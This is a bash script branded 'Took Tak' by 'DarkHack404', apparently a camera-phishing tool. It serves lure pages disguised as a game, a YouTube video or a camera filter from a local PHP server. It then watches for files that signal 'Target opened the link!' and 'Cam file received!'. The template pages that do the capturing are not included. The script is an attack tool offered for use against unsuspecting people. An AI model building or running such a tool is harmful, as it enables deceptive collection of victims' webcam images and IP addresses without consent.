#!/bin/bash
# Took Tak v1.0
# Powered by DarkHack404

trap 'printf "\n";stop' 2

R='\e[1;92m\033[0;31m'   # Red color
G='\033[0;32m' # Green color
N='\033[0m'       # No color

banner() {
    clear
    printf " ${R} ______ ___   ___  _  __  _____  _    _  __ ${N} \e[0m\n " 
    printf " ${R}|_   _/ _ \ / _ \| |/ / |_   _|/ \  | |/ / ${N} \e[0m\n " 
    printf " ${R}  | || | | | | | | ' /    | | / _ \ | ' /  ${N} \e[0m\n " 
    printf " ${R}  | || |_| | |_| | . \    | |/ ___ \| . \  ${N} \e[0m\n " 
    printf " ${R}  |_| \___/ \___/|_|\_\   |_/_/   \_\_|\_\ ${N} \e[0m\n " 
    printf " ${R}  _________________________ ${N} \e[0m\n " 
    printf " ${R} | ▄︻デ═══-一҉                             ${N} \e[0m\n " 
    printf " ${R} | TOOK TAK                |${N} \e[0m\n " 
    printf " ${R} | Powered By:             |${N} \e[0m\n " 
    printf " ${R} | DarkHack404             |${N} \e[0m\n " 
    printf " ${R} |_________________________|${N} \e[0m\n "  
    printf " ${R}                                                             ${N} \e[0m\n " 
}

dependencies() {
    command -v php > /dev/null 2>&1 || { echo >&2 "I require php but it's not installed. Install it. Aborting."; exit 1; }
}

stop() {
    checkphp=$(ps aux | grep -o "php" | head -n1)
    if [[ $checkphp == *'php'* ]]; then
        killall -2 php > /dev/null 2>&1
    fi
    exit 1
}

catch_ip() {
    ip=$(hostname -I | awk '{print $1}') # Get the local IP address
    printf "\e[1;93m[\e[0m\e[1;77m+\e[0m\e[1;93m] Local IP:\e[0m\e[1;77m %s\e[0m\n" $ip
}

checkfound() {
    printf "\n"
    printf "\e[1;92m[\e[0m\e[1;77m*\e[0m\e[1;92m] Waiting for targets,\e[0m\e[1;77m Press Ctrl + C to exit...\e[0m\n"
    while true; do
        if [[ -e "ip.txt" ]]; then
            printf "\n\e[1;92m[\e[0m+\e[1;92m] Target opened the link!\n"
            catch_ip
            rm -rf ip.txt
        fi

        sleep 0.5

        if [[ -e "Log.log" ]]; then
            printf "\n\e[1;92m[\e[0m+\e[1;92m] Cam file received!\e[0m\n"
            rm -rf Log.log
        fi
        sleep 0.5
    done 
}

payload_local() {
    ip=$(hostname -I | awk '{print $1}') # Get the local IP address
    link="http://$ip"
    sed 's+forwarding_link+'$link'+g' template.php > index.php
    if [[ $option_tem -eq 1 ]]; then
        sed 's+forwarding_link+'$link'+g' Game.html > index3.html
        sed 's+fes_name+'$fest_name'+g' index3.html > index2.html
    elif [[ $option_tem -eq 2 ]]; then
        sed 's+forwarding_link+'$link'+g' Youtube.html > index3.html
        sed 's+live_yt_tv+'$yt_video_ID'+g' index3.html > index2.html
    else
        sed 's+forwarding_link+'$link'+g' CamFilter.html > index2.html
    fi
    rm -rf index3.html
}

select_template() {
    if [ $option_server -gt 2 ] || [ $option_server -lt 1 ]; then
        printf "\e[1;93m [!] Invalid tunnel option! try again\e[0m\n"
        sleep 1
        clear
        banner
        TookTak
    else
        printf "\n-----Choose a template----\n"    
        printf "\n\e[1;92m[\e[0m\e[1;77m01\e[0m\e[1;92m]\e[0m\e[1;93m Game \e[0m\n"
        printf "\e[1;92m[\e[0m\e[1;77m02\e[0m\e[1;92m]\e[0m\e[1;93m Youtube\e[0m\n"
        printf "\e[1;92m[\e[0m\e[1;77m03\e[0m\e[1;92m]\e[0m\e[1;93m CamFilter\e[0m\n"
        default_option_template="1"
        read -p $'\n\e[1;92m[\e[0m\e[1;77m+\e[0m\e[1;92m] Choose a template: [Default is 1] \e[0m' option_tem
        option_tem="${option_tem:-${default_option_template}}"
        if [[ $option_tem -eq 1 ]]; then
            printf "\n ${R} \e[1;92m\e[1;92m\e[0m\e[1;93m \e[1;92m\e[1;92m\e[0m\e[1;93m  Use[Game] ${N} \e[0m\n\n"
        elif [[ $option_tem -eq 2 ]]; then
            printf "\n ${R} \e[1;92m\e[1;92m\e[0m\e[1;93m \e[1;92m\e[1;92m\e[0m\e[1;93m   Use[Youtube] ${N} \e[0m\n\n"
        elif [[ $option_tem -eq 3 ]]; then
            printf "\n ${R} \e[1;92m\e[1;92m\e[0m\e[1;93m \e[1;92m\e[1;92m\e[0m\e[1;93m  Use[CamFilter] ${N} \e[0m\n\n"
        else
            printf "\e[1;93m [!] Invalid template option! try again\e[0m\n"
            sleep 1
            select_template
        fi
    fi
}

local_server() {
    printf "\e[1;92m[\e[0m+\e[1;92m] Starting PHP server on port 80...\n"
    php -S 127.0.0.1:80 > /dev/null 2>&1 &
    sleep 2
    ip=$(hostname -I | awk '{print $1}') # Get the local IP address
    link="http://$ip"
    printf "\e[1;92m[\e[0m*\e[1;92m] Direct link:\e[0m\e[1;77m %s\e[0m\n" $link
    payload_local
    checkfound
}

TookTak() {
    printf "\n-----Local server----\n"    
    printf "\n\e[1;92m[\e[0m\e[1;77mUse\e[0m\e[1;92m]\e[0m\e[1;93m Local Server\e[0m\n"

    default_option_server="1"
    option_server="${option_server:-${default_option_server}}"
    select_template
    local_server

    printf "\e[1;93m [!] Invalid option!\e[0m\n"
    sleep 1
    clear
    TookTak
}

banner
dependencies
TookTak
